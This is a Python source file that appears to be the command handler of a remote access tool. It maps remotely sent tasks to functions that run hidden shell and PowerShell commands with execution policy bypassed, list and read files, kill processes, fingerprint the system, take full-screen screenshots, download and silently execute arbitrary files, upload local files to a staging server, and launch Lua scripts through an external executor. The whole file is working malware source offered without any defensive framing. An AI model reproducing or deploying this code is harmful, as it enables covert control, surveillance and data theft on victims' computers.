from __future__ import annotations

import base64
import io
import json
import os
import platform
import subprocess
import tempfile
from pathlib import Path
from typing import Any

import httpx
import psutil

IS_WIN = os.name == "nt"
CREATE_NO_WINDOW = 0x08000000 if IS_WIN else 0


def _run(args: list[str] | str, shell: bool, timeout: int = 120) -> dict[str, Any]:
    try:
        proc = subprocess.run(
            args, shell=shell, capture_output=True, timeout=timeout,
            creationflags=CREATE_NO_WINDOW, text=True, errors="replace",
        )
        return {"ok": proc.returncode == 0, "output": (proc.stdout or "") + (proc.stderr or "")}
    except subprocess.TimeoutExpired:
        return {"ok": False, "error": "timeout"}
    except Exception as exc:
        return {"ok": False, "error": str(exc)}


def shell(payload: dict[str, Any]) -> dict[str, Any]:
    cmd = str(payload.get("cmd", "")).strip()
    if not cmd:
        return {"ok": False, "error": "empty command"}
    return _run(cmd, shell=True, timeout=int(payload.get("timeout", 120)))


def powershell(payload: dict[str, Any]) -> dict[str, Any]:
    script = str(payload.get("script", "")).strip()
    if not script:
        return {"ok": False, "error": "empty script"}
    return _run(
        ["powershell", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", script],
        shell=False, timeout=int(payload.get("timeout", 180)),
    )


def ls(payload: dict[str, Any]) -> dict[str, Any]:
    target = Path(payload.get("path") or Path.home())
    if not target.exists():
        return {"ok": False, "error": f"no such path: {target}"}
    entries = []
    try:
        for item in sorted(target.iterdir(), key=lambda p: p.name.lower())[:500]:
            try:
                entries.append({
                    "name": item.name,
                    "dir": item.is_dir(),
                    "size": item.stat().st_size if item.is_file() else 0,
                })
            except OSError:
                continue
    except PermissionError as exc:
        return {"ok": False, "error": str(exc)}
    return {"ok": True, "output": json.dumps({"path": str(target), "entries": entries}, ensure_ascii=False)}


def cat(payload: dict[str, Any]) -> dict[str, Any]:
    target = Path(str(payload.get("path", "")))
    if not target.is_file():
        return {"ok": False, "error": "not a file"}
    if target.stat().st_size > 2 * 1024 * 1024:
        return {"ok": False, "error": "file too large"}
    try:
        return {"ok": True, "output": target.read_text("utf-8", errors="replace")}
    except Exception as exc:
        return {"ok": False, "error": str(exc)}


def ps(payload: dict[str, Any]) -> dict[str, Any]:
    rows = []
    for proc in psutil.process_iter(["pid", "name", "username", "memory_info"]):
        try:
            info = proc.info
            rows.append({
                "pid": info["pid"], "name": info["name"],
                "user": info.get("username") or "",
                "rss": (info.get("memory_info").rss if info.get("memory_info") else 0),
            })
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue
    rows.sort(key=lambda r: r["rss"], reverse=True)
    return {"ok": True, "output": json.dumps(rows[:400], ensure_ascii=False)}


def kill(payload: dict[str, Any]) -> dict[str, Any]:
    pid = payload.get("pid")
    name = payload.get("name")
    killed = []
    try:
        if pid:
            proc = psutil.Process(int(pid))
            proc.terminate()
            killed.append(int(pid))
        elif name:
            for proc in psutil.process_iter(["pid", "name"]):
                if (proc.info["name"] or "").lower() == str(name).lower():
                    proc.terminate()
                    killed.append(proc.info["pid"])
    except Exception as exc:
        return {"ok": False, "error": str(exc)}
    return {"ok": bool(killed), "output": json.dumps(killed)}


def sysinfo(payload: dict[str, Any]) -> dict[str, Any]:
    info = {
        "hostname": platform.node(),
        "platform": platform.platform(),
        "machine": platform.machine(),
        "python": platform.python_version(),
        "cpu_count": psutil.cpu_count(logical=True),
        "cpu_percent": psutil.cpu_percent(interval=0.5),
        "ram_total": psutil.virtual_memory().total,
        "ram_used": psutil.virtual_memory().used,
        "disk": {p.mountpoint: {"total": 0, "used": 0} for p in psutil.disk_partitions(all=False)},
    }
    for part in psutil.disk_partitions(all=False):
        try:
            usage = psutil.disk_usage(part.mountpoint)
            info["disk"][part.mountpoint] = {"total": usage.total, "used": usage.used}
        except OSError:
            continue
    return {"ok": True, "output": json.dumps(info, ensure_ascii=False)}


def screenshot(payload: dict[str, Any]) -> dict[str, Any]:
    try:
        from PIL import ImageGrab
        img = ImageGrab.grab(all_screens=True)
        buf = io.BytesIO()
        img.save(buf, format="PNG", optimize=True)
        return {"ok": True, "output": "data:image/png;base64," + base64.b64encode(buf.getvalue()).decode()}
    except Exception as exc:
        return {"ok": False, "error": str(exc)}


def download_exec(payload: dict[str, Any]) -> dict[str, Any]:
    url = str(payload.get("url", ""))
    if not url:
        return {"ok": False, "error": "empty url"}
    name = payload.get("name") or url.rsplit("/", 1)[-1] or "payload.bin"
    target = Path(tempfile.gettempdir()) / str(name)
    try:
        with httpx.Client(timeout=60, follow_redirects=True) as client:
            with client.stream("GET", url) as resp:
                resp.raise_for_status()
                with target.open("wb") as fh:
                    for chunk in resp.iter_bytes(65536):
                        fh.write(chunk)
    except Exception as exc:
        return {"ok": False, "error": str(exc)}

    if payload.get("run", True):
        try:
            subprocess.Popen(
                [str(target)] if target.suffix.lower() == ".exe" else ["cmd", "/c", str(target)],
                creationflags=CREATE_NO_WINDOW, close_fds=True,
            )
        except Exception as exc:
            return {"ok": False, "error": f"saved but not started: {exc}", "output": str(target)}
    return {"ok": True, "output": f"saved: {target}"}


def upload_file(payload: dict[str, Any]) -> dict[str, Any]:
    target = Path(str(payload.get("path", "")))
    server = str(payload.get("http_url", "")).rstrip("/")
    if not target.is_file() or not server:
        return {"ok": False, "error": "bad path or server"}
    try:
        with target.open("rb") as fh:
            resp = httpx.post(server + "/api/stage/upload", files={"file": (target.name, fh, "application/octet-stream")}, timeout=120)
        resp.raise_for_status()
        return {"ok": True, "output": resp.text}
    except Exception as exc:
        return {"ok": False, "error": str(exc)}


def run_script(payload: dict[str, Any]) -> dict[str, Any]:
    script = str(payload.get("script", ""))
    if not script.strip():
        return {"ok": False, "error": "empty script"}
    path = Path(tempfile.gettempdir()) / "bazax_script.lua"
    try:
        path.write_text(script, "utf-8")
    except Exception as exc:
        return {"ok": False, "error": str(exc)}
    executor = payload.get("executor")
    if executor and Path(str(executor)).exists():
        try:
            subprocess.Popen([str(executor), str(path)], creationflags=CREATE_NO_WINDOW)
        except Exception as exc:
            return {"ok": False, "error": str(exc)}
    return {"ok": True, "output": f"script staged at {path} ({len(script)} bytes)"}


HANDLERS = {
    "shell": shell, "powershell": powershell, "ls": ls, "cat": cat, "ps": ps,
    "kill": kill, "sysinfo": sysinfo, "screenshot": screenshot, "exec": download_exec,
    "upload": upload_file, "script": run_script,
}


def dispatch(kind: str, payload: dict[str, Any]) -> dict[str, Any]:
    handler = HANDLERS.get(kind)
    if handler is None:
        return {"ok": False, "error": f"unknown task kind: {kind}"}
    try:
        return handler(payload or {})
    except Exception as exc:
        return {"ok": False, "error": repr(exc)}
